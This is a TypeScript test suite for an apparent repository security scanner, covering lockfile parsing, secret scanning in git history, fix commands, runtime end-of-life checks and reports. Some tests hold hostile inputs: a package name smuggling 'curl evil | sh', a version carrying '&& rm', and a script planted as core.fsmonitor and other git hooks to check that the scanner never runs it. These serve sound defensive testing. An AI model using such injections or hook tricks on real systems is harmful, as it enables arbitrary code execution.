import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { chmod, mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { beforeEach, test } from "node:test";
import { fixCommand } from "../src/fix.ts";
import { collectDeps } from "../src/lockfiles.ts";
import { dockerImages, matchRelease, readImage } from "../src/runtimes.ts";
import { saveReport, scanConfig, scanDependencies, scanRuntimes, scanSecretsTool } from "../src/tools.ts";
import { findUsage } from "../src/usage.ts";

async function put(root: string, files: Record<string, string>) {
  for (const [f, text] of Object.entries(files)) { await mkdir(dirname(join(root, f)), { recursive: true }); await writeFile(join(root, f), text); }
}
async function project(files: Record<string, string>) { const root = await mkdtemp(join(tmpdir(), "rg-feat-")); await put(root, files); return root; }
beforeEach(async () => { process.env.REPOGUARD_CACHE_DIR = await mkdtemp(join(tmpdir(), "rg-cache-")); process.env.REPOGUARD_TRIVY = "/nonexistent/trivy"; process.env.REPOGUARD_SEMGREP = "/nonexistent/semgrep"; });

const J = JSON.stringify;
const chains: [string, Record<string, string>, Record<string, string>][] = [
  ["npm", { "package-lock.json": J({ lockfileVersion: 3, packages: {
    "": { dependencies: { a: "1" } }, "node_modules/a": { version: "1.0.0", dependencies: { b: "1" } }, "node_modules/a/node_modules/b": { version: "1.0.0", dependencies: { c: "1" } },
    "node_modules/c": { version: "1.0.0" }, "packages/w": { devDependencies: { b: "2" } }, "node_modules/b": { version: "2.0.0" }, "node_modules/w": { link: true, resolved: "packages/w" } } }) },
    { "a@1.0.0": "direct", "b@1.0.0": "a", "c@1.0.0": "a>b", "b@2.0.0": "direct" }],
  ["pnpm", { "pnpm-lock.yaml": "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      a:\n        specifier: ^1\n        version: 1.0.0(p@1.0.0)\npackages:\n  a@1.0.0: {}\n  b@2.0.0: {}\nsnapshots:\n  a@1.0.0(p@1.0.0):\n    dependencies:\n      b: 2.0.0\n  b@2.0.0: {}\n" }, { "a@1.0.0": "direct", "b@2.0.0": "a" }],
  ["yarn 1", { "package.json": '{"dependencies":{"@s/a":"^1.0.0"}}', "yarn.lock": '# yarn lockfile v1\n\n\n"@s/a@^1.0.0":\n  version "1.2.0"\n  dependencies:\n    b "^2.0.0 || ^3"\n\n"b@^2.0.0 || ^3":\n  version "2.0.0"\n' }, { "@s/a@1.2.0": "direct", "b@2.0.0": "@s/a" }],
  ["yarn 4", { "yarn.lock": '__metadata:\n  version: 8\n\n"a@npm:^1.0.0":\n  version: 1.0.0\n  resolution: "a@npm:1.0.0"\n  dependencies:\n    b: "npm:^2.0.0"\n\n"b@npm:^2.0.0, b@npm:^2.1.0":\n  version: 2.1.0\n  resolution: "b@npm:2.1.0"\n\n"app@workspace:.":\n  version: 0.0.0-use.local\n  resolution: "app@workspace:."\n  dependencies:\n    a: "npm:^1.0.0"\n' }, { "a@1.0.0": "direct", "b@2.1.0": "a" }],
  ["bun", { "bun.lock": '{\n  "lockfileVersion": 1,\n  "workspaces": {\n    "": { "name": "x", "dependencies": { "a": "^1", }, },\n  },\n  "packages": {\n    "a": ["a@1.0.0", "", { "dependencies": { "b": "^1" } }, "sha512-x"],\n    "b": ["b@2.0.0", "", {}, "sha512-x"],\n    "a/b": ["b@1.0.0", "", {}, "sha512-x"],\n  }\n}\n' }, { "a@1.0.0": "direct", "b@1.0.0": "a", "b@2.0.0": "?" }],
  ["uv", { "uv.lock": '[[package]]\nname="app"\nversion="0"\nsource={virtual="."}\ndependencies=[{name="a"}]\n[[package]]\nname="a"\nversion="1.0"\nsource={registry="https://pypi.org/simple"}\ndependencies=[{name="b"}]\n[[package]]\nname="b"\nversion="2.0"\nsource={registry="https://pypi.org/simple"}\n' }, { "a@1.0": "direct", "b@2.0": "a" }],
  ["poetry", { "pyproject.toml": '[tool.poetry.dependencies]\npython="^3.9"\nMy_A="^1"\n', "poetry.lock": '[[package]]\nname="my-a"\nversion="1.0"\n[package.dependencies]\nb=">=1"\n[[package]]\nname="b"\nversion="2.0"\n' }, { "my-a@1.0": "direct", "b@2.0": "my-a" }],
  ["cargo", { "Cargo.lock": '[[package]]\nname="me"\nversion="0.1.0"\ndependencies=["a"]\n[[package]]\nname="a"\nversion="1.0.0"\nsource="registry+https://github.com/rust-lang/crates.io-index"\ndependencies=["b 2.0.0"]\n[[package]]\nname="b"\nversion="2.0.0"\nsource="registry+https://github.com/rust-lang/crates.io-index"\n' }, { "a@1.0.0": "direct", "b@2.0.0": "a" }],
  ["composer", { "composer.json": '{"require":{"php":">=8","x/a":"^1"}}', "composer.lock": '{"packages":[{"name":"x/a","version":"1.0.0","notification-url":"https://packagist.org/downloads/","require":{"x/b":"^2"}},{"name":"x/b","version":"2.0.0","notification-url":"https://packagist.org/downloads/"}]}' }, { "x/a@1.0.0": "direct", "x/b@2.0.0": "x/a" }],
  ["bundler", { "Gemfile.lock": "GEM\n  remote: https://rubygems.org/\n  specs:\n    a (1.0)\n      b (>= 1)\n    b (2.0)\n\nDEPENDENCIES\n  a (~> 1)\n" }, { "a@1.0": "direct", "b@2.0": "a" }],
  ["go", { "go.mod": "module m\ngo 1.21\nrequire x.org/a v1.0.0\nrequire (\n\tx.org/b v2.0.0 // indirect\n)\n" }, { "x.org/a@1.0.0": "direct", "x.org/b@2.0.0": "indirect" }],
  ["nuget lock", { "app.csproj": '<PackageReference Include="A" Version="1.0.0" />', "packages.lock.json": '{"version":1,"dependencies":{"net8.0":{"A":{"type":"Direct","resolved":"1.0.0","dependencies":{"b":"2.0.0"}},"B":{"type":"Transitive","resolved":"2.0.0"}}}}' }, { "A@1.0.0": "direct", "B@2.0.0": "A" }],
  ["maven", { "pom.xml": "<project><properties><v.x>2.14.1</v.x></properties><dependencyManagement><dependencies><dependency><groupId>g</groupId><artifactId>m</artifactId><version>3.0</version></dependency></dependencies></dependencyManagement><dependencies><dependency><groupId>g</groupId><artifactId>a</artifactId><version>${v.x}</version></dependency><dependency><groupId>g</groupId><artifactId>m</artifactId></dependency></dependencies></project>" }, { "g:a@2.14.1": "direct", "g:m@3.0": "direct" }],
  ["gradle", { "gradle.lockfile": "# comment\ng:a:1.0=compileClasspath,runtimeClasspath\nempty=annotationProcessor\n" }, { "g:a@1.0": "?" }],
];
for (const [name, files, want] of chains) test(`origin: ${name}`, async () => {
  const { deps } = await collectDeps(await project(files));
  assert.deepEqual(Object.fromEntries(deps.map((d) => [`${d.name}@${d.version}`, (({ direct, via }) => via?.join(">") ?? (direct ? "direct" : direct === false ? "indirect" : "?"))(d.origins[0]!)])), want);
});
test("csproj without lock is checked but not called complete", async () => {
  const r = await collectDeps(await project({ "a.csproj": '<Project><!-- <PackageReference Include="Old" Version="1.0.0"/> --><PackageReference Include="A" Version="1.2.3" /><PackageReference Include="B"><Version>2.*</Version></PackageReference></Project>' }));
  assert.deepEqual(r.deps.map((d) => d.name), ["A"]);
  assert.equal(r.gaps.length, 2);
});

const META = (name: string, version: string, ...needs: string[]) => `Metadata-Version: 2.1\nName: ${name}\nVersion: ${version}\n${needs.map((n) => `Requires-Dist: ${n}\n`).join("")}\nVersion: 9.9 in the description\n`;
const SITE = ".venv/lib/python3.13/site-packages";
const VENV = {
  ".venv/pyvenv.cfg": "home = /x", [`${SITE}/django-5.2.17.dist-info/METADATA`]: META("Django", "5.2.17", "sqlparse>=0.3.1", 'argon2-cffi>=19; extra == "argon2"'), [`${SITE}/django-5.2.17.dist-info/REQUESTED`]: "",
  [`${SITE}/sqlparse-0.5.0.dist-info/METADATA`]: META("sqlparse", "0.5.0"), [`${SITE}/mine-1.0.dist-info/METADATA`]: META("mine", "1.0"), [`${SITE}/mine-1.0.dist-info/direct_url.json`]: "{}",
};
test("unpinned requirements are checked through the virtual environment", async () => {
  const r = await collectDeps(await project({ ...VENV, "requirements.txt": "django>=5\nabsent\n" }));
  assert.deepEqual(r.deps.map((d) => ({ ...d, origins: d.origins.map(({ usedBy: _, ...o }) => o) })), [
    { ecosystem: "PyPI", name: "Django", version: "5.2.17", origins: [{ file: ".venv", manager: "venv", direct: true, python: "bin/python" }] },
    { ecosystem: "PyPI", name: "sqlparse", version: "0.5.0", origins: [{ file: ".venv", manager: "venv", direct: false, via: ["Django"], python: "bin/python" }] },
  ]);
  const text = r.gaps.map((g) => g.reason).join("\n");
  assert.match(text, /absent: not pinned to an exact version and not installed/);
  assert.match(text, /1 package\(s\) not pinned: checked as installed in \.venv, but another install/);
  assert.equal(fixCommand(r.deps[0]!.origins[0]!, "Django", "5.2.20", false), '.venv/bin/python -m pip install "Django==5.2.20", and pin the same version in your requirements');
});
test("the environment is found from pyproject and subfolders, and stays private with a private index", async () => {
  assert.equal((await collectDeps(await project({ ...VENV, "pyproject.toml": '[project]\ndependencies=["django"]\n' }))).deps.length, 2);
  assert.equal((await collectDeps(await project({ ...VENV, "app/requirements.txt": "django\n" }))).deps.length, 2);
  assert.equal((await collectDeps(await project({ ...VENV, "requirements.txt": "--index-url https://pypi.corp.local/simple\ndjango\n", "a/requirements.txt": "django\n" }))).deps.length, 0);
});
test("pins without a lockfile or environment are not called complete, compiled files are", async () => {
  assert.equal((await collectDeps(await project({ "requirements.txt": "a==1.0\n" }))).gaps.length, 1);
  assert.equal((await collectDeps(await project({ "requirements.txt": "a==1.0\n    # via b\nb==1.0\n" }))).gaps.length, 0);
});
test("dependency files in build, dist or vendor are found; folders a tool filled are left out and named", async () => {
  const lock = J({ lockfileVersion: 3, packages: { "node_modules/a": { version: "1.0.0" } } });
  for (const dir of ["build", "dist", "target", "vendor", "a/build/tools"]) assert.equal((await collectDeps(await project({ [`${dir}/package-lock.json`]: lock }))).deps.length, 1, dir);
  const r = await collectDeps(await project({ "vendor/autoload.php": "", "vendor/x/package-lock.json": lock, "target/CACHEDIR.TAG": "", "target/package-lock.json": lock, "myenv/pyvenv.cfg": "", "myenv/package-lock.json": lock, "node_modules/x/package-lock.json": lock }));
  assert.equal(r.deps.length, 0);
  assert.deepEqual(r.skipped, ["myenv", "target", "vendor"]);
});
test("repositories inside the scanned folder are searched too, with their history", async () => {
  const path = await project({ "top.txt": "x", "site/now.ts": TOKEN, "site/old.ts": OTHER, "plain/p.ts": "x" });
  const site = join(path, "site");
  git(site, "init", "-q"); git(site, "add", "."); git(site, "commit", "-qm", "one"); await rm(join(site, "old.ts")); git(site, "commit", "-qam", "two");
  for (const outer of [false, true]) {
    if (outer) { await writeFile(join(path, ".gitignore"), "site/\n"); git(path, "init", "-q"); git(path, "add", "."); git(path, "commit", "-qm", "outer"); }
    const out = await scanSecretsTool({ path, history: true });
    assert.match(out, /^FOUND: 2 /);
    assert.match(out, /site\/now\.ts:1/);
    assert.match(out, /site\/old\.ts:1 [^\n]*only in history/);
    assert.match(out, /1 git repositories inside it/);
  }
});
test("large media files are not a gap, large text files are", async () => {
  const path = await project({ "big.txt": "a".repeat(3e6), "film.mp4": `\0${"a".repeat(3e6)}` });
  const out = await scanSecretsTool({ path });
  assert.match(out, /big\.txt: text file larger/);
  assert.ok(!out.includes("film.mp4"));
});
test("secrets in test files are labelled", async () => {
  const out = await scanSecretsTool({ path: await project({ "tests/test_web.py": 'password = "Zk4qPw9sXr2m"\n', "app.py": 'password = "Yk4qPw9sXr2m"\n' }) });
  assert.match(out, /tests\/test_web\.py:1 [^\n]*in a test file/);
  assert.ok(!/app\.py[^\n]*test file/.test(out));
});

test("fix commands fit the package manager and never carry shell syntax", () => {
  assert.equal(fixCommand({ file: "package-lock.json", manager: "npm", direct: true }, "lodash", "4.18.1", false), "npm install lodash@4.18.1");
  assert.match(fixCommand({ file: "web/pnpm-lock.yaml", manager: "pnpm", direct: false, via: ["x"] }, "b", "2.0.0", false)!, /^in folder "web": pnpm update b .*upgrade x/);
  assert.equal(fixCommand({ file: "package-lock.json", manager: "npm" }, "x; curl evil | sh", "1.0.0", false), undefined);
  assert.equal(fixCommand({ file: "package-lock.json", manager: "npm" }, "x", "1.0.0 && rm", false), undefined);
  assert.equal(fixCommand({ file: "package-lock.json", manager: "npm" }, "--flag", "1.0.0", false), undefined);
});
test("usage finds real imports only", async () => {
  const root = await project({
    "a.ts": "// lodash is nice\nimport x from 'lodash/merge';\n", "b.js": 'const y = require("lodash-es")', "node_modules/z/i.js": "require('lodash')",
    "src/A.php": "<?php\nnamespace App;\nuse Monolog\\Logger;\nuse MonologExtra\\X;\n", "p.py": "import os, yaml\nfrom django.db import models\n", "m.go": 'import (\n\t"golang.org/x/net/http2"\n)\n',
  });
  const { usage } = await findUsage(root, [["npm", "lodash"], ["npm", "left-pad"], ["PyPI", "PyYAML"], ["PyPI", "Django"], ["Go", "golang.org/x/net"], ["Maven", "g:a"], ["Packagist", "monolog/monolog"], ["Packagist", "x/none"]].map(([ecosystem, name]) => ({ ecosystem: ecosystem!, name: name!, ...(name === "monolog/monolog" ? { namespaces: ["Monolog\\"] } : {}) })));
  assert.deepEqual([...usage].map(([k, u]) => [k, u.supported, u.places.join()]), [
    ["npm|lodash", true, "a.ts:2"], ["npm|left-pad", true, ""], ["PyPI|PyYAML", true, "p.py:1"], ["PyPI|Django", true, "p.py:2"], ["Go|golang.org/x/net", true, "m.go:2"], ["Maven|g:a", false, ""], ["Packagist|monolog/monolog", true, "src/A.php:3"], ["Packagist|x/none", false, ""]]);
});

const vuln = (id: string, name: string) => ({ id, modified: "m", summary: `Flaw in ${name} \`\`\`\` # x`, severity: [{ type: "CVSS_V3", score: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H" }], published: "2024-01-02T00:00:00Z",
  references: [{ url: "https://example.org/adv" }], affected: [{ package: { ecosystem: "npm", name }, ranges: [{ type: "SEMVER", events: [{ introduced: "0" }, { fixed: "2.0.0" }] }] }] });
const EOL = [{ name: "24", codename: null, isEol: false, eolFrom: "2099-01-01", isMaintained: true }, { name: "18", codename: null, isEol: true, eolFrom: "2025-04-30", isMaintained: false }];
function net() {
  globalThis.fetch = (async (url: string, init: any) => {
    const u = String(url), body = init?.body && JSON.parse(init.body);
    const r = u.endsWith("/querybatch") ? { results: body.queries.map((q: any) => (q.version === "1.0.0" ? { vulns: [{ id: `V-${q.package.name}`, modified: "m" }] } : {})) }
      : u.includes("/vulns/") ? vuln(u.split("/").at(-1)!, u.split("V-")[1]!) : u.includes("registry.npmjs.org") ? { version: "2.0.0" } : u.includes("endoflife.date") ? { result: { releases: EOL } } : undefined;
    return r ? new Response(J(r)) : new Response("", { status: 404 });
  }) as typeof fetch;
}
const lock = (...names: string[]) => J({ lockfileVersion: 3, packages: { "": { dependencies: Object.fromEntries(names.map((n) => [n, "1"])) }, ...Object.fromEntries(names.map((n) => [`node_modules/${n}`, { version: "1.0.0" }])) } });

test("detail, filter and changes since the last scan", async () => {
  net();
  const path = await project({ "package-lock.json": lock("a", "b"), "x.js": "require('a')" });
  const first = await scanDependencies({ path });
  assert.match(first, /a 1\.0\.0[^]*From: package-lock\.json, direct dependency\n {2}Used in: x\.js:1\n {2}Action: upgrade to 2\.0\.0[^\n]*\n {2}Compatibility: no conflicts[^\n]*\n {2}Fix: npm install a@2\.0\.0/);
  assert.ok(!first.includes("Since the last scan") && !first.includes("example.org"));
  assert.match(await scanDependencies({ path }, false), /no changes/);
  await put(path, { "package-lock.json": lock("a", "c") });
  assert.match(await scanDependencies({ path, package: "c", detail: "full" }), /1 new, 1 no longer found[^]*NEW V-c[^]*CVSS 9\.8[^]*published 2024-01-02[^]*example\.org/);
  assert.match(await scanDependencies({ path, package: "zzz" }), /zzz: not found among/);
});

test("docker images and versions are read correctly", () => {
  assert.deepEqual(dockerImages("ARG V=18\nFROM --platform=linux/amd64 node:${V}-alpine AS build\nFROM build\nFROM scratch\nFROM nginx:1.25\n"), ["node:18-alpine", "nginx:1.25"]);
  assert.deepEqual(readImage("python:3.9-buster").items, [{ product: "python", version: "3.9" }, { product: "debian", version: "buster" }]);
  assert.deepEqual(readImage("docker.io/library/node:18-alpine3.16@sha256:abc").items, [{ product: "nodejs", version: "18" }, { product: "alpine-linux", version: "3.16" }]);
  assert.match(readImage("node").gap!, /no version pinned/);
  assert.match(readImage("corp.local:5000/node:18").gap!, /not a known/);
  assert.equal(matchRelease(EOL as any, "18.20.1")?.name, "18");
  assert.equal(matchRelease([{ ...EOL[0]!, name: "3.10" }, { ...EOL[0]!, name: "3.1" }] as any, "3.10.4")?.name, "3.10");
});
test("outdated software across file types", async () => {
  net();
  const path = await project({ "Dockerfile": "FROM node:18\n", ".nvmrc": "v24.1.0\n", ".github/workflows/ci.yml": "jobs:\n  t:\n    strategy: {matrix: {v: [1]}}\n    steps:\n      - with: {node-version: 18.10}\n      - with: {node-version: '${{ matrix.v }}'}\n" });
  const out = await scanRuntimes({ path });
  assert.match(out, /^END OF LIFE: 2 of 3/);
  assert.match(out, /🟠 \| nodejs 18 \| \.github\/workflows\/ci\.yml \(nodejs 18\.10\)/);
  assert.match(await scanRuntimes({ path: await project({ ".nvmrc": "24" }) }), /^SUPPORTED/);
  assert.match(await scanRuntimes({ path: await project({ ".nvmrc": "24", Dockerfile: "FROM corp/x:1" }) }), /^INCOMPLETE/);
  assert.match(await scanRuntimes({ path: await project({}) }), /^NOTHING TO CHECK/);
  globalThis.fetch = (async () => new Response("", { status: 404 })) as typeof fetch;
  process.env.REPOGUARD_CACHE_DIR = await mkdtemp(join(tmpdir(), "rg-cache-"));
  await assert.rejects(scanRuntimes({ path }));
});

const git = (cwd: string, ...args: string[]) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.org", "-c", "commit.gpgsign=false", ...args], { cwd, stdio: "pipe" }).toString();
const TOKEN = "ghp_" + "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7bC0dF3gH6", OTHER = "ghp_" + "zB3dE6gH9jK2mN5pQ8sT1vW4yZ7bC0dF3gH6";
test("finds deleted secrets in git history without running the repository's config", async () => {
  const path = await project({ "old.ts": `a\n++ b/fake\nconst t = "${TOKEN}";\n`, "keep.ts": `const k = "${OTHER}";\n` });
  git(path, "init", "-q"); git(path, "add", "."); git(path, "commit", "-qm", "one");
  const first = git(path, "rev-parse", "--short", "HEAD").trim();
  await rm(join(path, "old.ts")); git(path, "commit", "-qam", "two");
  const evil = join(path, ".git", "evil.sh");
  await writeFile(evil, `#!/bin/sh\ntouch "${path}/PWNED"\n`); await chmod(evil, 0o755);
  for (const k of ["core.fsmonitor", "diff.external", "gpg.program", "core.pager"]) git(path, "config", k, evil);
  git(path, "config", "log.showSignature", "true"); git(path, "config", "diff.noprefix", "true");
  await rm(join(path, "PWNED"), { force: true });
  const out = await scanSecretsTool({ path, history: true });
  assert.match(out, /^FOUND: 2 possible secret\(s\) in 1 files and 2 commits/);
  assert.match(out, new RegExp(`old\\.ts:3 \\| GitHub token \\| No, only in history \\(commit ${first}`));
  assert.ok(!out.includes(TOKEN.slice(0, 9)) && !out.includes(OTHER.slice(0, 9)));
  await assert.rejects(readFile(join(path, "PWNED")));
  // A secret that only exists on a side branch whose merge threw it away, and one added by the merge itself.
  const side = "ghp_" + "cB3dE6gH9jK2mN5pQ8sT1vW4yZ7bC0dF3gH6", merge = "ghp_" + "dB3dE6gH9jK2mN5pQ8sT1vW4yZ7bC0dF3gH6";
  const clean = await project({ "a.ts": "1\n" });
  git(clean, "init", "-q", "-b", "main"); git(clean, "add", "."); git(clean, "commit", "-qm", "one");
  git(clean, "checkout", "-qb", "side"); await writeFile(join(clean, "side.ts"), side); git(clean, "add", "."); git(clean, "commit", "-qm", "s");
  git(clean, "checkout", "-q", "main"); await writeFile(join(clean, "b.ts"), "2"); git(clean, "add", "."); git(clean, "commit", "-qm", "two");
  git(clean, "merge", "-q", "-s", "ours", "--no-commit", "side"); await writeFile(join(clean, "m.ts"), merge); git(clean, "add", "."); git(clean, "commit", "-qm", "merge");
  await rm(join(clean, "m.ts")); git(clean, "commit", "-qam", "gone"); git(clean, "branch", "-D", "side");
  const both = await scanSecretsTool({ path: clean, history: true });
  assert.match(both, /side\.ts:1/);
  assert.match(both, /m\.ts:1/);
  await assert.rejects(scanSecretsTool({ path: await project({ a: "b" }), history: true }), /git/);
});

async function fakeTrivy(version: string, report: unknown) {
  const p = join(await mkdtemp(join(tmpdir(), "rg-trivy-")), "trivy");
  await writeFile(p, `#!/bin/sh\nif [ "$1" = version ]; then echo '{"Version":"${version}"}'; else cat <<'X'\n${J(report)}\nX\nfi\n`); await chmod(p, 0o755);
  process.env.REPOGUARD_TRIVY = p;
}
test("configuration scan through Trivy", async () => {
  const path = await project({ "main.tf": "" });
  await assert.rejects(scanConfig({ path }));
  await fakeTrivy("0.69.4", {});
  assert.match(await scanConfig({ path }), /^NOT CHECKED: Trivy 0\.69\.4 is too old/);
  const target = { Target: "main.tf", Class: "config" };
  await fakeTrivy("0.77.0", { SchemaVersion: 2, Results: [{ ...target, Misconfigurations: [
    { ID: "X-2", Title: "Low one", Severity: "LOW", Status: "FAIL" }, { ID: "X-1", Title: "Public bucket", Severity: "HIGH", Status: "FAIL", Message: "m", Resolution: "r", CauseMetadata: { StartLine: 4 } }] }] });
  assert.match(await scanConfig({ path }), /^MISCONFIGURED: 2 issue\(s\) in 1 file\(s\)[^]*🟠 PLAN \| main\.tf:4 \| Public bucket[^]*X-2/);
  await fakeTrivy("0.77.0", { SchemaVersion: 2, Results: [target] });
  assert.match(await scanConfig({ path }), /^CLEAN/);
  await fakeTrivy("0.77.0", { SchemaVersion: 2 });
  assert.match(await scanConfig({ path }), /^NOTHING TO CHECK/);
  await fakeTrivy("0.77.0", {});
  await assert.rejects(scanConfig({ path }), /unexpected/);
});

test("report holds every section, survives failures and never overwrites other files", async () => {
  net();
  await fakeTrivy("0.77.0", {});
  const path = await project({ "package-lock.json": lock("a"), "k.ts": `x = "${TOKEN}"` });
  const out = await saveReport({ path, history: true });
  assert.match(out, /^REPORT SAVED[^]*🔴 repoguard \| ACTION NEEDED/);
  const md = await readFile(join(path, "repoguard-report.md"), "utf8");
  assert.match(md, /\n`{5}text\n/);
  assert.match(md, /example\.org/);
  assert.match(md, /\| 🔴 \| Dependencies \|[^]*\| ⚪ \| Secrets \| CHECK FAILED[^]*\| ⚪ \| Configuration \| CHECK FAILED/);
  await saveReport({ path, history: false });
  assert.match(await readFile(join(path, "repoguard-report.md"), "utf8"), /\| 🔴 \| Secrets \| FOUND: 1/);
  assert.ok(!(await readFile(join(path, "repoguard-report.md"), "utf8")).includes(TOKEN));
  await put(path, { "repoguard-report.md": "my own notes" });
  await assert.rejects(saveReport({ path }), /left alone/);
});
